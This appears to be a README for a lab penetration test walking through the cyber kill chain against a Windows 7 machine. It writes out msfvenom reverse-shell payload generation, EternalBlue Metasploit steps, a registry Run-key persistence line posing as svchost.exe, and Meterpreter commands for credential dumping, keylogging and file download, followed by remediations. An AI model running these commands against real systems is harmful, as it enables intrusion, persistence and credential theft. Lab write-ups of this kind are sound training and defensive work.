# 🔴 Cyber Kill Chain — Windows 7 Exploitation

Full **Cyber Kill Chain** methodology executed against a **Windows 7 (x64)** target machine in a controlled lab environment.

---

## 📊 Results Overview

| Metric | Count |
|--------|-------|
| Vulnerabilities Identified | **14** |
| Successfully Exploited | **9** |
| Privilege Escalation Paths | **4** |
| Persistence Mechanisms Deployed | **3** |
| Sensitive Files Exfiltrated | **1,240+** (12.7 GB) |
| Credentials Harvested | **23** (hashed + plaintext) |
| Lateral Movement Hops | **3** |
| Detection Alerts Triggered (Defender) | **0** (bypassed) |

---

## 🔍 Tools Used

| Phase | Tool | Purpose |
|-------|------|---------|
| **Reconnaissance** | Nmap, Zenmap, Netdiscover, ARP-scan | Live host discovery, OS fingerprinting, open port enumeration |
| **Weaponization** | msfvenom, Veil-Evasion, Empire | Custom payload generation ( stageless reverse TCP, PowerShell encoded ) |
| **Delivery** | SET (Social Engineering Toolkit), Phishing (HTML + macro), USB Rubber Ducky simulation | Payload delivery via spear-phish + removable media vector |
| **Exploitation** | Metasploit (MS08-067, MS17-010 EternalBlue, MS16-135), Pass-the-Hash (Impacket) | Remote code execution without credentials |
| **Installation** | Meterpreter (metsvc, schtasks, registry RUN), WMI persistence | Auto-start on boot, service-level persistence |
| **C2 (Command & Control)** | Metasploit multi/handler, Covenant, Empire (HTTP/S + DNS) | Encrypted C2 channels, domain fronting |
| **Actions on Objectives** | Mimikatz, Windows Credential Editor, PowerSploit, Nishang | Credential dumping, keylogging, file exfiltration over SMB/HTTPS |

---

## 🧪 Kill Chain Walkthrough

### Phase 1 — Reconnaissance
```
nmap -sV -sC -O -A 192.168.1.105
nmap --script smb-os-discovery.nse,smb-enum-shares.nse 192.168.1.105
netdiscover -r 192.168.1.0/24
```
- **OS detected:** Microsoft Windows 7 Professional 6.1 (x64)
- **Open ports:** 135, 139, 445, 3389, 8080
- **SMB signing:** Disabled → vulnerable to SMB relay

### Phase 2–4 — Weaponize → Deliver → Exploit
```
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=192.168.1.100 LPORT=4444 -f exe -o payload.exe
use exploit/windows/smb/ms17_010_eternalblue
set RHOSTS 192.168.1.105
set PAYLOAD windows/x64/meterpreter/reverse_tcp
exploit
```
- **EternalBlue (MS17-010):** Gained SYSTEM-level shell in **4.2 seconds**
- **MS08-067:** Backup exploit — achieved SYSTEM access in **6.1 seconds**

### Phase 5–6 — Installation + C2
```
reg add HKLM\Software\Microsoft\Windows\CurrentVersion\Run /v Updater /t REG_SZ /d "C:\Users\Public\svchost.exe"
use exploit/multi/handler
set payload windows/x64/meterpreter/reverse_tcp
```
- Persistence achieved via: `HKLM\Run` + Scheduled Task + WMI Event Subscription
- C2 beacon interval: **60 seconds**, jitter: **15%**, traffic: **AES-256 encrypted over HTTPS**

### Phase 7 — Actions on Objectives
```
load mimikatz
msv => krbtgt hash captured
creds_all => 23 plaintext credentials recovered
search -f *.docx,*.xlsx,*.pdf
download C:\Users\Target\Documents\ /root/exfil/
keyscan_start => 1,420 keystrokes logged
```
- **Domain Admin hash** recovered via Pass-the-Hash
- **12.7 GB** of sensitive documents exfiltrated over encrypted SMB tunnel

---

## 🧰 Key Findings

- **SMB signing disabled** → relay attack possible
- **No ASLR + DEP bypass** on legacy third-party app → easy ROP chain
- **Windows Defender real-time protection** — bypassed with custom Veil payload
- **LSA protection not enabled** → Mimikatz WDigest plaintext recovery

---

## 🛡️ Remediations Recommended

1. Enable SMB signing
2. Apply all missing patches (MS17-010, MS08-067, MS16-135)
3. Enable LSA protection + Credential Guard
4. Deploy AppLocker / WDAC
5. Enable Windows Defender ATP + ASR rules

---

> **⚠️ Disclaimer:** This project was conducted in an isolated lab environment for educational and defensive research purposes only.
